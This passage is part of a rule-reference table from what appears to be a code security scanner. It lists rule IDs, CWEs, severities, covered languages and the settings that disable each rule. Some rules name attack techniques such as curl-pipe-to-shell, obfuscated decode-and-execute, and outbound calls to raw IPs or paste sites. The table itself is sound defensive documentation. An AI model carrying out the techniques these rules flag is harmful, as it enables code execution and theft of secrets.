| ------------------------------------------------------------------------------------ | -------- | -------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------------------------------------------------------------------------------------- |
| [`SEC_SSRF`](#secssrf)                                                               | CWE-918  | HIGH     | JavaScript, TypeScript, Python (Flask, Django, FastAPI)                                                                                                                        | `disabledRules: ["SEC_SSRF"]` (or `ssrfRulesEnabled: false`)                                              |
| [`SEC_OPEN_REDIRECT`](#secopenredirect)                                              | CWE-601  | MEDIUM   | JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)                                                                                                              | `disabledRules: ["SEC_OPEN_REDIRECT"]` (or `openRedirectRulesEnabled: false`)                             |
| [`SEC_PATH_TRAVERSAL`](#secpathtraversal)                                            | CWE-22   | HIGH     | JavaScript, TypeScript (Node.js), Python                                                                                                                                       | `disabledRules: ["SEC_PATH_TRAVERSAL"]` (or `pathTraversalRulesEnabled: false`)                           |
| [`SEC_ZIP_SLIP`](#seczipslip)                                                        | CWE-22   | HIGH     | JavaScript, TypeScript (Node.js), Python                                                                                                                                       | `disabledRules: ["SEC_ZIP_SLIP"]` (or `pathTraversalRulesEnabled: false`)                                 |
| [`SEC_JS_PROTOTYPE_POLLUTION_DIRECT`](#secjsprototypepollutiondirect)                | CWE-1321 | HIGH     | JavaScript, TypeScript                                                                                                                                                         | `disabledRules: ["SEC_JS_PROTOTYPE_POLLUTION_DIRECT"]` (or `patternRulesEnabled: false`)                  |
| [`SEC_JS_PROTOTYPE_POLLUTION_DYNAMIC_ASSIGN`](#secjsprototypepollutiondynamicassign) | CWE-1321 | HIGH     | JavaScript, TypeScript                                                                                                                                                         | `disabledRules: ["SEC_JS_PROTOTYPE_POLLUTION_DYNAMIC_ASSIGN"]` (or `patternRulesEnabled: false`)          |
| [`SEC_JS_PROTOTYPE_POLLUTION_OBJECT_ASSIGN`](#secjsprototypepollutionobjectassign)   | CWE-1321 | MEDIUM   | JavaScript, TypeScript                                                                                                                                                         | `disabledRules: ["SEC_JS_PROTOTYPE_POLLUTION_OBJECT_ASSIGN"]` (or `patternRulesEnabled: false`)           |
| [`SEC_REDOS`](#secredos)                                                             | CWE-1333 | HIGH     | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_REDOS"]` (or `redosRulesEnabled: false`)                                            |
| [`SEC_CORS_WILDCARD_CREDENTIALS`](#seccorswildcardcredentials)                       | CWE-942  | HIGH     | JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)                                                                                                              | `disabledRules: ["SEC_CORS_WILDCARD_CREDENTIALS"]` (or `corsCookieRulesEnabled: false`)                   |
| [`SEC_CORS_ORIGIN_REFLECTION`](#seccorsoriginreflection)                             | CWE-942  | HIGH     | JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)                                                                                                              | `disabledRules: ["SEC_CORS_ORIGIN_REFLECTION"]` (or `corsCookieRulesEnabled: false`)                      |
| [`SEC_COOKIE_MISSING_HTTPONLY`](#seccookiemissinghttponly)                           | CWE-1004 | MEDIUM   | JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)                                                                                                              | `disabledRules: ["SEC_COOKIE_MISSING_HTTPONLY"]` (or `corsCookieRulesEnabled: false`)                     |
| [`SEC_COOKIE_MISSING_SECURE`](#seccookiemissingsecure)                               | CWE-614  | HIGH     | JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)                                                                                                              | `disabledRules: ["SEC_COOKIE_MISSING_SECURE"]` (or `corsCookieRulesEnabled: false`)                       |
| [`SEC_COOKIE_MISSING_SAMESITE`](#seccookiemissingsamesite)                           | CWE-1275 | MEDIUM   | JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)                                                                                                              | `disabledRules: ["SEC_COOKIE_MISSING_SAMESITE"]` (or `corsCookieRulesEnabled: false`)                     |
| [`SEC_JWT_MISSING_VERIFICATION`](#secjwtmissingverification)                         | CWE-347  | CRITICAL | JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)                                                                                                                          | `disabledRules: ["SEC_JWT_MISSING_VERIFICATION"]` (or `jwtRulesEnabled: false`)                           |
| [`SEC_JWT_NONE_ALGORITHM`](#secjwtnonealgorithm)                                     | CWE-327  | CRITICAL | JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)                                                                                                                          | `disabledRules: ["SEC_JWT_NONE_ALGORITHM"]` (or `jwtRulesEnabled: false`)                                 |
| [`SEC_JWT_WEAK_LITERAL_SECRET`](#secjwtweakliteralsecret)                            | CWE-798  | CRITICAL | JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)                                                                                                                          | `disabledRules: ["SEC_JWT_WEAK_LITERAL_SECRET"]` (or `jwtRulesEnabled: false`)                            |
| [`SEC_JWT_EXCESSIVE_EXPIRY`](#secjwtexcessiveexpiry)                                 | CWE-613  | HIGH     | JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)                                                                                                                          | `disabledRules: ["SEC_JWT_EXCESSIVE_EXPIRY"]` (or `jwtRulesEnabled: false`)                               |
| [`SEC_CRYPTO_WEAK_HASH`](#seccryptoweakhash)                                         | CWE-328  | HIGH     | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_CRYPTO_WEAK_HASH"]` (or `weakCryptoRulesEnabled: false`)                            |
| [`SEC_CRYPTO_WEAK_CIPHER_OR_ECB`](#seccryptoweakcipherorecb)                         | CWE-327  | CRITICAL | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_CRYPTO_WEAK_CIPHER_OR_ECB"]` (or `weakCryptoRulesEnabled: false`)                   |
| [`SEC_CRYPTO_STATIC_IV`](#seccryptostaticiv)                                         | CWE-329  | HIGH     | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_CRYPTO_STATIC_IV"]` (or `weakCryptoRulesEnabled: false`)                            |
| [`SEC_CRYPTO_INSECURE_RANDOM`](#seccryptoinsecurerandom)                             | CWE-338  | HIGH     | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_CRYPTO_INSECURE_RANDOM"]` (or `weakCryptoRulesEnabled: false`)                      |
| [`SEC_CRYPTO_WEAK_RSA_KEY`](#seccryptoweakrsakey)                                    | CWE-326  | HIGH     | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_CRYPTO_WEAK_RSA_KEY"]` (or `weakCryptoRulesEnabled: false`)                         |
| [`SEC_DEFAULT_CREDENTIAL_PAIR`](#secdefaultcredentialpair)                           | CWE-798  | HIGH     | Docker Compose, YAML, JSON, Environment Configs, SQL Seeds                                                                                                                     | `disabledRules: ["SEC_DEFAULT_CREDENTIAL_PAIR"]` (or `defaultCredentialRulesEnabled: false`)              |
| [`SEC_WEAK_DEFAULT_PASSWORD`](#secweakdefaultpassword)                               | CWE-798  | HIGH     | Docker Compose, YAML, JSON, CI Workflows, SQL Seeds                                                                                                                            | `disabledRules: ["SEC_WEAK_DEFAULT_PASSWORD"]` (or `defaultCredentialRulesEnabled: false`)                |
| [`SEC_SAAS_ATLASSIAN_TOKEN`](#secsaasatlassiantoken)                                 | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, YAML                                                                                                                       | `disabledRules: ["SEC_SAAS_ATLASSIAN_TOKEN"]` (or `saasTokenRulesEnabled: false`)                         |
| [`SEC_SAAS_AIRTABLE_PAT`](#secsaasairtablepat)                                       | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_SAAS_AIRTABLE_PAT"]` (or `saasTokenRulesEnabled: false`)                            |
| [`SEC_SAAS_HUBSPOT_TOKEN`](#secsaashubspottoken)                                     | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_SAAS_HUBSPOT_TOKEN"]` (or `saasTokenRulesEnabled: false`)                           |
| [`SEC_SAAS_SALESFORCE_SECRET`](#secsaassalesforcesecret)                             | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_SAAS_SALESFORCE_SECRET"]` (or `saasTokenRulesEnabled: false`)                       |
| [`SEC_SAAS_AUTH0_SECRET`](#secsaasauth0secret)                                       | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_SAAS_AUTH0_SECRET"]` (or `saasTokenRulesEnabled: false`)                            |
| [`SEC_SAAS_OKTA_TOKEN`](#secsaasoktatoken)                                           | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Shell                                                                                                                      | `disabledRules: ["SEC_SAAS_OKTA_TOKEN"]` (or `saasTokenRulesEnabled: false`)                              |
| [`SEC_SAAS_ZENDESK_TOKEN`](#secsaaszendesktoken)                                     | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Shell                                                                                                                      | `disabledRules: ["SEC_SAAS_ZENDESK_TOKEN"]` (or `saasTokenRulesEnabled: false`)                           |
| [`SEC_SAAS_SHOPIFY_TOKEN`](#secsaasshopifytoken)                                     | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_SAAS_SHOPIFY_TOKEN"]` (or `saasTokenRulesEnabled: false`)                           |
| [`SEC_SAAS_NOTION_TOKEN`](#secsaasnotiontoken)                                       | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_SAAS_NOTION_TOKEN"]` (or `saasTokenRulesEnabled: false`)                            |
| [`SEC_PAY_RAZORPAY_SECRET`](#secpayrazorpaysecret)                                   | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_PAY_RAZORPAY_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                     |
| [`SEC_DATA_DATABRICKS_TOKEN`](#secdatadatabrickstoken)                               | CWE-798  | HIGH     | Environment Config, Python, JavaScript, TypeScript, YAML                                                                                                                       | `disabledRules: ["SEC_DATA_DATABRICKS_TOKEN"]` (or `dataPlatformRulesEnabled: false`)                     |
| [`SEC_PAY_PAYTM_SECRET`](#secpaypaytmsecret)                                         | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_PAY_PAYTM_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                        |
| [`SEC_DATA_SNOWFLAKE_CREDENTIALS`](#secdatasnowflakecredentials)                     | CWE-798  | HIGH     | Environment Config, Python, Java, JavaScript, TypeScript                                                                                                                       | `disabledRules: ["SEC_DATA_SNOWFLAKE_CREDENTIALS"]` (or `dataPlatformRulesEnabled: false`)                |
| [`SEC_PAY_PAYPAL_SECRET`](#secpaypaypalsecret)                                       | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python, Shell                                                                                                                      | `disabledRules: ["SEC_PAY_PAYPAL_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                       |
| [`SEC_DATA_ELASTICSEARCH_KEY`](#secdataelasticsearchkey)                             | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Shell                                                                                                                      | `disabledRules: ["SEC_DATA_ELASTICSEARCH_KEY"]` (or `dataPlatformRulesEnabled: false`)                    |
| [`SEC_PAY_PLAID_SECRET`](#secpayplaidsecret)                                         | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_PAY_PLAID_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                        |
| [`SEC_DATA_KAFKA_SASL_CREDENTIALS`](#secdatakafkasaslcredentials)                    | CWE-798  | HIGH     | Java Properties, Environment Config, YAML, JavaScript, TypeScript, Python                                                                                                      | `disabledRules: ["SEC_DATA_KAFKA_SASL_CREDENTIALS"]` (or `dataPlatformRulesEnabled: false`)               |
| [`SEC_PAY_SQUARE_SECRET`](#secpaysquaresecret)                                       | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_PAY_SQUARE_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                       |
| [`SEC_DATA_MONGODB_ATLAS_KEY`](#secdatamongodbatlaskey)                              | CWE-798  | HIGH     | Environment Config, Shell, Terraform, JavaScript, TypeScript, Python                                                                                                           | `disabledRules: ["SEC_DATA_MONGODB_ATLAS_KEY"]` (or `dataPlatformRulesEnabled: false`)                    |
| [`SEC_PAY_ADYEN_SECRET`](#secpayadyensecret)                                         | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_PAY_ADYEN_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                        |
| [`SEC_DATA_PLANETSCALE_TOKEN`](#secdataplanetscaletoken)                             | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, YAML                                                                                                                       | `disabledRules: ["SEC_DATA_PLANETSCALE_TOKEN"]` (or `dataPlatformRulesEnabled: false`)                    |
| [`SEC_PAY_CASHFREE_SECRET`](#secpaycashfreesecret)                                   | CWE-798  | CRITICAL | Environment Config, JavaScript, TypeScript, Python                                                                                                                             | `disabledRules: ["SEC_PAY_CASHFREE_SECRET"]` (or `paymentGatewayRulesEnabled: false`)                     |
| [`SEC_DATA_SUPABASE_SERVICE_ROLE_JWT`](#secdatasupabaseservicerolejwt)               | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, YAML                                                                                                                       | `disabledRules: ["SEC_DATA_SUPABASE_SERVICE_ROLE_JWT"]` (or `dataPlatformRulesEnabled: false`)            |
| [`SEC_CLOUD_ALIBABA_ACCESS_KEY`](#seccloudalibabaaccesskey)                          | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Terraform                                                                                                                  | `disabledRules: ["SEC_CLOUD_ALIBABA_ACCESS_KEY"]` (or `cloudProviderRulesEnabled: false`)                 |
| [`SEC_CLOUD_TENCENT_SECRET`](#seccloudtencentsecret)                                 | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Terraform                                                                                                                  | `disabledRules: ["SEC_CLOUD_TENCENT_SECRET"]` (or `cloudProviderRulesEnabled: false`)                     |
| [`SEC_CLOUD_HUAWEI_SECRET`](#seccloudhuaweisecret)                                   | CWE-798  | HIGH     | Environment Config, Python, JavaScript, TypeScript, Terraform                                                                                                                  | `disabledRules: ["SEC_CLOUD_HUAWEI_SECRET"]` (or `cloudProviderRulesEnabled: false`)                      |
| [`SEC_CLOUD_ORACLE_SIGNING_KEY`](#seccloudoraclesigningkey)                          | CWE-798  | HIGH     | Environment Config, OCI Config, Python, Terraform                                                                                                                              | `disabledRules: ["SEC_CLOUD_ORACLE_SIGNING_KEY"]` (or `cloudProviderRulesEnabled: false`)                 |
| [`SEC_CLOUD_IBM_CLOUD_KEY`](#seccloudibmcloudkey)                                    | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Terraform                                                                                                                  | `disabledRules: ["SEC_CLOUD_IBM_CLOUD_KEY"]` (or `cloudProviderRulesEnabled: false`)                      |
| [`SEC_CLOUD_LINODE_TOKEN`](#seccloudlinodetoken)                                     | CWE-798  | HIGH     | Environment Config, Shell, JavaScript, TypeScript, Python                                                                                                                      | `disabledRules: ["SEC_CLOUD_LINODE_TOKEN"]` (or `cloudProviderRulesEnabled: false`)                       |
| [`SEC_CLOUD_VULTR_TOKEN`](#seccloudvultrtoken)                                       | CWE-798  | HIGH     | Environment Config, Shell, JavaScript, TypeScript, Python                                                                                                                      | `disabledRules: ["SEC_CLOUD_VULTR_TOKEN"]` (or `cloudProviderRulesEnabled: false`)                        |
| [`SEC_CLOUD_SCALEWAY_TOKEN`](#seccloudscalewaytoken)                                 | CWE-798  | HIGH     | Environment Config, JavaScript, TypeScript, Python, Terraform                                                                                                                  | `disabledRules: ["SEC_CLOUD_SCALEWAY_TOKEN"]` (or `cloudProviderRulesEnabled: false`)                     |
| [`SEC_SENSITIVE_FILE_NAME`](#secsensitivefilename)                                   | CWE-200  | HIGH     | All Repositories                                                                                                                                                               | `disabledRules: ["SEC_SENSITIVE_FILE_NAME"]`                                                              |
| [`SEC_ERROR_STACK_EXPOSURE`](#secerrorstackexposure)                                 | CWE-209  | HIGH     | JavaScript, TypeScript (Express), Python (Flask, FastAPI)                                                                                                                      | `disabledRules: ["SEC_ERROR_STACK_EXPOSURE"]` (or `errorStackDebugRulesEnabled: false`)                   |
| [`SEC_ERROR_EXCEPTION_EXPOSURE`](#secerrorexceptionexposure)                         | CWE-209  | MEDIUM   | JavaScript, TypeScript (Express), Python (Flask, FastAPI)                                                                                                                      | `disabledRules: ["SEC_ERROR_EXCEPTION_EXPOSURE"]` (or `errorStackDebugRulesEnabled: false`)               |
| [`SEC_ERROR_DB_EXPOSURE`](#secerrordbexposure)                                       | CWE-209  | HIGH     | JavaScript, TypeScript (Express), Python (Flask, FastAPI)                                                                                                                      | `disabledRules: ["SEC_ERROR_DB_EXPOSURE"]` (or `errorStackDebugRulesEnabled: false`)                      |
| [`SEC_DEBUG_MODE_ENABLED`](#secdebugmodeenabled)                                     | CWE-489  | HIGH     | Python (Flask, Django, FastAPI), JavaScript, TypeScript                                                                                                                        | `disabledRules: ["SEC_DEBUG_MODE_ENABLED"]` (or `errorStackDebugRulesEnabled: false`)                     |
| [`SEC_PY_TLS_VERIFY_DISABLED`](#secpytlsverifydisabled)                              | CWE-295  | CRITICAL | Python                                                                                                                                                                         | `disabledRules: ["SEC_PY_TLS_VERIFY_DISABLED"]` (or `patternRulesEnabled: false`)                         |
| [`SEC_PY_UNSAFE_YAML_LOAD`](#secpyunsafeyamlload)                                    | CWE-502  | HIGH     | Python                                                                                                                                                                         | `disabledRules: ["SEC_PY_UNSAFE_YAML_LOAD"]` (or `patternRulesEnabled: false`)                            |
| [`SEC_PY_UNSAFE_PICKLE`](#secpyunsafepickle)                                         | CWE-502  | CRITICAL | Python                                                                                                                                                                         | `disabledRules: ["SEC_PY_UNSAFE_PICKLE"]` (or `patternRulesEnabled: false`)                               |
| [`SEC_PY_DEBUG_ENABLED`](#secpydebugenabled)                                         | CWE-489  | HIGH     | Python                                                                                                                                                                         | `disabledRules: ["SEC_PY_DEBUG_ENABLED"]` (or `patternRulesEnabled: false`)                               |
| [`SEC_JS_TLS_REJECT_UNAUTHORIZED`](#secjstlsrejectunauthorized)                      | CWE-295  | CRITICAL | JavaScript, TypeScript                                                                                                                                                         | `disabledRules: ["SEC_JS_TLS_REJECT_UNAUTHORIZED"]` (or `patternRulesEnabled: false`)                     |
| [`SEC_JS_EVAL_USAGE`](#secjsevalusage)                                               | CWE-95   | HIGH     | JavaScript, TypeScript                                                                                                                                                         | `disabledRules: ["SEC_JS_EVAL_USAGE"]` (or `patternRulesEnabled: false`)                                  |
| [`SEC_JS_DANGEROUS_INNER_HTML`](#secjsdangerousinnerhtml)                            | CWE-79   | HIGH     | JavaScript, TypeScript                                                                                                                                                         | `disabledRules: ["SEC_JS_DANGEROUS_INNER_HTML"]` (or `patternRulesEnabled: false`)                        |
| [`SEC_SHELL_CHMOD_777`](#secshellchmod777)                                           | CWE-732  | HIGH     | Shell, Bash                                                                                                                                                                    | `disabledRules: ["SEC_SHELL_CHMOD_777"]` (or `patternRulesEnabled: false`)                                |
| [`SEC_SHELL_CURL_PIPE_SH`](#secshellcurlpipesh)                                      | CWE-494  | CRITICAL | Shell, Bash                                                                                                                                                                    | `disabledRules: ["SEC_SHELL_CURL_PIPE_SH"]` (or `patternRulesEnabled: false`)                             |
| [`DEPENDENCY_TYPOSQUAT`](#dependencytyposquat)                                       | CWE-1104 | HIGH     | npm (package.json, lockfiles), Python (requirements.txt)                                                                                                                       | `disabledRules: ["DEPENDENCY_TYPOSQUAT"]`                                                                 |
| [`DEPENDENCY_GIT_OR_TARBALL`](#dependencygitortarball)                               | CWE-829  | HIGH     | npm (package.json, lockfiles), Python (requirements.txt)                                                                                                                       | `disabledRules: ["DEPENDENCY_GIT_OR_TARBALL"]`                                                            |
| [`DEPENDENCY_LIFECYCLE_SCRIPT`](#dependencylifecyclescript)                          | CWE-506  | HIGH     | npm (package.json)                                                                                                                                                             | `disabledRules: ["DEPENDENCY_LIFECYCLE_SCRIPT"]`                                                          |
| [`SEC_LICENSE_DENIED`](#seclicensedenied)                                            | CWE-1104 | HIGH     | npm (package.json, lockfiles), Python (requirements.txt, Pipfile.lock, poetry.lock)                                                                                            | `disabledRules: ["SEC_LICENSE_DENIED"]` (or `licenses.enabled: false`)                                    |
| [`SEC_LICENSE_UNKNOWN`](#seclicenseunknown)                                          | CWE-1104 | LOW      | npm (package.json, lockfiles), Python (requirements.txt, Pipfile.lock, poetry.lock)                                                                                            | `disabledRules: ["SEC_LICENSE_UNKNOWN"]` (or `licenses.reportUnknown: false`)                             |
| [`SEC_OBFUSC_DECODE_EXECUTE`](#secobfuscdecodeexecute)                               | CWE-506  | HIGH     | JavaScript, TypeScript, Python                                                                                                                                                 | `disabledRules: ["SEC_OBFUSC_DECODE_EXECUTE"]`                                                            |
| [`SEC_OBFUSC_LONG_BASE64_BLOB`](#secobfusclongbase64blob)                            | CWE-506  | MEDIUM   | All Source Files (excluding lockfiles & small data URIs)                                                                                                                       | `disabledRules: ["SEC_OBFUSC_LONG_BASE64_BLOB"]`                                                          |
| [`SEC_OBFUSC_LONG_HEX_BLOB`](#secobfusclonghexblob)                                  | CWE-506  | MEDIUM   | All Source Files (excluding lockfiles)                                                                                                                                         | `disabledRules: ["SEC_OBFUSC_LONG_HEX_BLOB"]`                                                             |
| [`SEC_OUTBOUND_RAW_IP`](#secoutboundrawip)                                           | CWE-200  | MEDIUM   | All Source Files                                                                                                                                                               | `disabledRules: ["SEC_OUTBOUND_RAW_IP"]`                                                                  |
| [`SEC_OUTBOUND_URL_SHORTENER`](#secoutboundurlshortener)                             | CWE-829  | MEDIUM   | All Source Files                                                                                                                                                               | `disabledRules: ["SEC_OUTBOUND_URL_SHORTENER"]`                                                           |
| [`SEC_OUTBOUND_PASTE_SITE`](#secoutboundpastesite)                                   | CWE-829  | MEDIUM   | All Source Files                                                                                                                                                               | `disabledRules: ["SEC_OUTBOUND_PASTE_SITE"]`                                                              |
| [`SEC_UNICODE_BIDI_CONTROL`](#secunicodebidicontrol)                                 | CWE-1007 | HIGH     | All Source Files                                                                                                                                                               | `disabledRules: ["SEC_UNICODE_BIDI_CONTROL"]` (or `unicodeRulesEnabled: false`)                           |
| [`SEC_UNICODE_ZERO_WIDTH`](#secunicodezerowidth)                                     | CWE-1007 | HIGH     | All Source Files                                                                                                                                                               | `disabledRules: ["SEC_UNICODE_ZERO_WIDTH"]` (or `unicodeRulesEnabled: false`)                             |
| [`SEC_UNICODE_HOMOGLYPH_IDENTIFIER`](#secunicodehomoglyphidentifier)                 | CWE-1007 | HIGH     | All Source Files (excluding i18n/docs)                                                                                                                                         | `disabledRules: ["SEC_UNICODE_HOMOGLYPH_IDENTIFIER"]` (or `unicodeRulesEnabled: false`)                   |
| [`IAC_DOCKERFILE_USER_ROOT`](#iacdockerfileuserroot)                                 | CWE-250  | HIGH     | Dockerfile                                                                                                                                                                     | `disabledRules: ["IAC_DOCKERFILE_USER_ROOT"]` (or `iacRulesEnabled: false`)                               |
| [`IAC_K8S_PRIVILEGED_CONTAINER`](#iack8sprivilegedcontainer)                         | CWE-250  | HIGH     | Kubernetes YAML                                                                                                                                                                | `disabledRules: ["IAC_K8S_PRIVILEGED_CONTAINER"]` (or `iacRulesEnabled: false`)                           |
| [`IAC_K8S_HOSTPATH_VOLUME`](#iack8shostpathvolume)                                   | CWE-732  | HIGH     | Kubernetes YAML                                                                                                                                                                | `disabledRules: ["IAC_K8S_HOSTPATH_VOLUME"]` (or `iacRulesEnabled: false`)                                |
| [`IAC_LATEST_IMAGE_TAG`](#iaclatestimagetag)                                         | CWE-829  | MEDIUM   | Dockerfile, Kubernetes YAML                                                                                                                                                    | `disabledRules: ["IAC_LATEST_IMAGE_TAG"]` (or `iacRulesEnabled: false`)                                   |
| [`IAC_TF_OPEN_INGRESS`](#iactfopeningress)                                           | CWE-284  | HIGH     | Terraform (.tf)                                                                                                                                                                | `disabledRules: ["IAC_TF_OPEN_INGRESS"]` (or `iacRulesEnabled: false`)                                    |
| [`IAC_TF_PUBLIC_S3_ACL`](#iactfpublics3acl)                                          | CWE-732  | HIGH     | Terraform (.tf)                                                                                                                                                                | `disabledRules: ["IAC_TF_PUBLIC_S3_ACL"]` (or `iacRulesEnabled: false`)                                   |
| [`IAC_TF_UNENCRYPTED_STORAGE`](#iactfunencryptedstorage)                             | CWE-311  | HIGH     | Terraform (.tf)                                                                                                                                                                | `disabledRules: ["IAC_TF_UNENCRYPTED_STORAGE"]` (or `iacRulesEnabled: false`)                             |
| [`IAC_DOCKER_SOCKET_MOUNT`](#iacdockersocketmount)                                   | CWE-250  | CRITICAL | Docker Compose, Kubernetes YAML                                                                                                                                                | `disabledRules: ["IAC_DOCKER_SOCKET_MOUNT"]` (or `iacRulesEnabled: false`)                                |
| [`IAC_CONTAINER_HOST_NAMESPACE`](#iaccontainerhostnamespace)                         | CWE-250  | HIGH     | Docker Compose, Kubernetes YAML                                                                                                                                                | `disabledRules: ["IAC_CONTAINER_HOST_NAMESPACE"]` (or `iacRulesEnabled: false`)                           |
| [`IAC_K8S_PRIVILEGE_ESCALATION_OR_CAP`](#iack8sprivilegeescalationorcap)             | CWE-250  | HIGH     | Kubernetes YAML                                                                                                                                                                | `disabledRules: ["IAC_K8S_PRIVILEGE_ESCALATION_OR_CAP"]` (or `iacRulesEnabled: false`)                    |
| [`IAC_TF_IAM_WILDCARD_POLICY`](#iactfiamwildcardpolicy)                              | CWE-732  | HIGH     | Terraform (.tf)                                                                                                                                                                | `disabledRules: ["IAC_TF_IAM_WILDCARD_POLICY"]` (or `iacRulesEnabled: false`)                             |
| [`IAC_IAM_WILDCARD_FULL_ADMIN`](#iaciamwildcardfulladmin)                            | CWE-269  | CRITICAL | IAM JSON, YAML, Terraform (.tf)                                                                                                                                                | `disabledRules: ["IAC_IAM_WILDCARD_FULL_ADMIN"]` (or `iacRulesEnabled: false`)                            |
| [`IAC_IAM_WILDCARD_PRINCIPAL_NO_CONDITIONS`](#iaciamwildcardprincipalnoconditions)   | CWE-284  | HIGH     | IAM JSON, YAML                                                                                                                                                                 | `disabledRules: ["IAC_IAM_WILDCARD_PRINCIPAL_NO_CONDITIONS"]` (or `iacRulesEnabled: false`)               |
| [`IAC_IAM_PASSROLE_WILDCARD`](#iaciampassrolewildcard)                               | CWE-269  | HIGH     | IAM JSON, Terraform (.tf)                                                                                                                                                      | `disabledRules: ["IAC_IAM_PASSROLE_WILDCARD"]` (or `iacRulesEnabled: false`)                              |
| [`IAC_K8S_CLUSTER_ADMIN_OR_WILDCARD_RBAC`](#iack8sclusteradminorwildcardrbac)        | CWE-269  | CRITICAL | Kubernetes RBAC YAML                                                                                                                                                           | `disabledRules: ["IAC_K8S_CLUSTER_ADMIN_OR_WILDCARD_RBAC"]` (or `iacRulesEnabled: false`)                 |
| [`IAC_DOCKERFILE_SECRET_ENV_ARG`](#iacdockerfilesecretenvarg)                        | CWE-798  | HIGH     | Dockerfile                                                                                                                                                                     | `disabledRules: ["IAC_DOCKERFILE_SECRET_ENV_ARG"]` (or `iacRulesEnabled: false`)                          |
| [`IAC_DOCKERFILE_CURL_PIPE_SHELL`](#iacdockerfilecurlpipeshell)                      | CWE-494  | HIGH     | Dockerfile                                                                                                                                                                     | `disabledRules: ["IAC_DOCKERFILE_CURL_PIPE_SHELL"]` (or `iacRulesEnabled: false`)                         |
| [`IAC_COMPOSE_PRIVILEGED_CONTAINER`](#iaccomposeprivilegedcontainer)                 | CWE-250  | HIGH     | Docker Compose                                                                                                                                                                 | `disabledRules: ["IAC_COMPOSE_PRIVILEGED_CONTAINER"]` (or `iacRulesEnabled: false`)                       |
| [`WORKFLOW_PULL_REQUEST_TARGET_CHECKOUT`](#workflowpullrequesttargetcheckout)        | CWE-94   | CRITICAL | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_PULL_REQUEST_TARGET_CHECKOUT"]`                                                |
| [`WORKFLOW_SCRIPT_INJECTION`](#workflowscriptinjection)                              | CWE-94   | HIGH     | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_SCRIPT_INJECTION"]`                                                            |
| [`WORKFLOW_UNPINNED_ACTION`](#workflowunpinnedaction)                                | CWE-829  | MEDIUM   | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_UNPINNED_ACTION"]`                                                             |
| [`WORKFLOW_PERMISSIONS_BROAD_OR_MISSING`](#workflowpermissionsbroadormissing)        | CWE-250  | HIGH     | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_PERMISSIONS_BROAD_OR_MISSING"]`                                                |
| [`WORKFLOW_SECRETS_INHERIT_THIRD_PARTY`](#workflowsecretsinheritthirdparty)          | CWE-200  | HIGH     | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_SECRETS_INHERIT_THIRD_PARTY"]`                                                 |
| [`SEC_REGISTRY_PYPI_TOKEN`](#secregistrypypitoken)                                   | CWE-798  | CRITICAL | All Source Files, .pypirc                                                                                                                                                      | `disabledRules: ["SEC_REGISTRY_PYPI_TOKEN"]` (or `registryTokenRulesEnabled: false`)                      |
| [`SEC_REGISTRY_RUBYGEMS_KEY`](#secregistryrubygemskey)                               | CWE-798  | CRITICAL | All Source Files, .gem/credentials                                                                                                                                             | `disabledRules: ["SEC_REGISTRY_RUBYGEMS_KEY"]` (or `registryTokenRulesEnabled: false`)                    |
